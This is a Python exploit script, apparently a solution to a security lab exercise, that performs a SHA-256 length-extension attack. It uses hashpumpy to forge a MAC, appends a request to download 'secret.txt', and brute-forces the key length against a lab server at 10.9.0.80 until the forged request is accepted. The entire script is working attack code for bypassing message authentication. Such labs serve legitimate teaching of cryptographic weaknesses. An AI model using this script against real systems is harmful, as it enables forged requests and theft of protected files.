from hashpumpy import hashpump
import urllib.parse, requests, hashlib

# key is only used to compute the orig_mac locally for testing (you already know it)
key = "123456"
myname = "attacker"
uid = "1001"
cmd = "1"
orig_msg = f"myname={myname}&uid={uid}&lstcmd={cmd}"
orig_mac = hashlib.sha256((key + ":" + orig_msg).encode('utf-8', 'surrogateescape')).hexdigest()

target = "http://10.9.0.80/"
append = "&download=secret.txt"

for keylen in range(4, 49):
    new_mac, new_msg = hashpump(orig_mac, orig_msg, append, keylen)
    forged_query = urllib.parse.quote(new_msg, safe="=&")
    url = f"{target}?{forged_query}&mac={new_mac}"
    print(f"[keylen={keylen}] trying...")
    try:
        r = requests.get(url, timeout=3)
    except Exception as e:
        print("request error:", e)
        continue
    if "Yes, your MAC is valid" in r.text:
        print("\n*** SUCCESS with keylen =", keylen, "***")
        print("URL:", url)
        print("Response excerpt:\n", r.text[:1200])
        break
    else:
        print("Not valid")
else:
    print("No valid forge found in range 4..48. Try wider keylen range.")
